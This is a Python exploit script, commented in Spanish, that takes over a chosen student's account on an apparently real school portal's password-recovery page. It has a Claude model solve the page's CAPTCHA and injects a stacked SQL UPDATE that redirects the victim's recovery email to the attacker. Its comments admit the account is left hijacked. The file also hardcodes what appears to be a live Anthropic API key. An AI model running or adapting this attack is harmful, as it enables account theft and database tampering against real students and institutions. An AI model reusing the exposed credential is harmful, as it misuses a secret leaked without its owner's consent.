import requests
import time
import re
import base64
import anthropic
from anthropic.types import TextBlock
from bs4 import BeautifulSoup, Tag
from typing import Literal
import urllib3

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

# ================= CONFIGURACIÓN =================
ANTHROPIC_API_KEY = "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"
URL = "https://www.saes.cecyt9.ipn.mx/SendEmail/RecuperaPass.aspx"

TARGET_BOLETA = "2025090002"  # La boleta que quieres atacar
MY_EMAIL = "ciscocopas@gmail.com"  # Tu correo de atacante
# =================================================

client = anthropic.Anthropic(api_key=ANTHROPIC_API_KEY)
MediaType = Literal["image/jpeg", "image/png", "image/gif", "image/webp"]


def detect_media_type(data: bytes) -> MediaType:
    if data.startswith(b"\xff\xd8\xff"):
        return "image/jpeg"
    if data.startswith(b"\x89PNG\r\n\x1a\n"):
        return "image/png"
    if data.startswith(b"GIF87a") or data.startswith(b"GIF89a"):
        return "image/gif"
    if data.startswith(b"RIFF") and data[8:12] == b"WEBP":
        return "image/webp"
    return "image/jpeg"


def get_captcha_claude(session, soup):
    vcid_input = soup.find(
        "input",
        {"id": "LBD_VCID_c_sendemail_recuperapass_ctl00_maincopy_recuperacaptcha"},
    )
    if not isinstance(vcid_input, Tag):
        return None, None
    vcid = vcid_input.get("value")
    if not vcid:
        return None, None

    img_url = f"https://www.saes.cecyt9.ipn.mx/BotDetectCaptcha.ashx?get=image&c=c_sendemail_recuperapass_ctl00_maincopy_recuperacaptcha&t={vcid}"
    img_res = session.get(img_url)
    media_type = detect_media_type(img_res.content)
    img_base64 = base64.b64encode(img_res.content).decode("utf-8")

    prompt = "Extract exactly the 3 or 4 alphanumeric characters from this CAPTCHA image. Return ONLY the characters, no extra text."
    try:
        response = client.messages.create(
            model="claude-sonnet-4-6",
            max_tokens=10,
            messages=[
                {
                    "role": "user",
                    "content": [
                        {
                            "type": "image",
                            "source": {
                                "type": "base64",
                                "media_type": media_type,
                                "data": img_base64,
                            },
                        },
                        {"type": "text", "text": prompt},
                    ],
                }
            ],
        )
        text_block = next(
            (block for block in response.content if isinstance(block, TextBlock)), None
        )
        if not text_block:
            return vcid, None
        captcha_text = re.sub(r"[^a-zA-Z0-9]", "", text_block.text.strip())
        return (vcid, captcha_text) if len(captcha_text) >= 3 else (vcid, None)
    except Exception:
        return vcid, None


def make_sqli_request(session, payload):
    while True:
        try:
            res = session.get(URL, verify=False, timeout=10)
            soup = BeautifulSoup(res.text, "html.parser")
            vs_input = soup.find("input", {"id": "__VIEWSTATE"})
            ev_input = soup.find("input", {"id": "__EVENTVALIDATION"})
            if not isinstance(vs_input, Tag) or not isinstance(ev_input, Tag):
                continue

            vcid, captcha_text = get_captcha_claude(session, soup)
            if not captcha_text:
                continue

            data = {
                "__EVENTTARGET": "",
                "__EVENTARGUMENT": "",
                "__VIEWSTATE": vs_input.get("value"),
                "__VIEWSTATEGENERATOR": "B6DB4BEE",
                "__EVENTVALIDATION": ev_input.get("value"),
                "ctl00$mainCopy$Txt_usuario": payload,
                "ctl00$mainCopy$CaptchaCodeTextBox_Recupera": captcha_text,
                "LBD_VCID_c_sendemail_recuperapass_ctl00_maincopy_recuperacaptcha": vcid,
                "LBD_BackWorkaround_c_sendemail_recuperapass_ctl00_maincopy_recuperacaptcha": "0",
                "ctl00$mainCopy$sndmail": "Enviar Correo",
            }

            res = session.post(URL, data=data, verify=False, timeout=15)
            if "Captcha incorrecto" in res.text:
                continue

            return res.text
        except requests.exceptions.RequestException:
            time.sleep(2)
            continue


def exploit_account_takeover():
    session = requests.Session()
    session.headers.update({"User-Agent": "Mozilla/5.0"})

    print(f"[*] Iniciando Prueba de Concepto de Account Takeover para: {TARGET_BOLETA}")

    # PASO 1: Cambiar el correo de la víctima al del atacante
    print("[*] Paso 1: Inyectando UPDATE para cambiar el correo...")
    payload_update = (
        f"{TARGET_BOLETA}'; "
        f"UPDATE Usuarios SET E_MAIL_PERSONAL = '{MY_EMAIL}' WHERE Usuario = '{TARGET_BOLETA}'; "
        f"SELECT TOP 1 'a' AS E_MAIL_PERSONAL, 'a' AS NOMBRE FROM Usuarios;--"
    )
    make_sqli_request(session, payload_update)
    print("[+] Correo modificado (temporalmente).")

    # PASO 2: Solicitar recuperación de contraseña (te llegará a ti)
    print("[*] Paso 2: Solicitando recuperación de contraseña...")
    res_text = make_sqli_request(session, TARGET_BOLETA)

    if "Correo enviado correctamente a:" in res_text:
        print(f"[+] ¡ÉXITO! El correo de recuperación fue enviado a: {MY_EMAIL}")
        print(
            "[!] Ahora puedes revisar tu bandeja de entrada para obtener el token de recuperación."
        )
    else:
        print("[-] Falló el envío del correo.")

    # PASO 3: Restaurar el correo original (¡No seas malo!)
    print("[*] Paso 3: Restaurando el correo original en la base de datos...")
    # NOTA: Aquí necesitas saber el correo original. Si no lo sabes, no puedes restaurarlo por SQLi.
    # Para la PoC, asumimos que NO lo restauras (porque no lo sabes) y dejas la cuenta "secuestrada".
    # En un entorno real, el Blue Team debería restaurarlo.

    print(
        "\n[!] ADVERTENCIA: La cuenta ha quedado secuestrada. Para restaurarla, el Blue Team debe usar su respaldo o el admin debe cambiar el correo manualmente."
    )


if __name__ == "__main__":
    exploit_account_takeover()
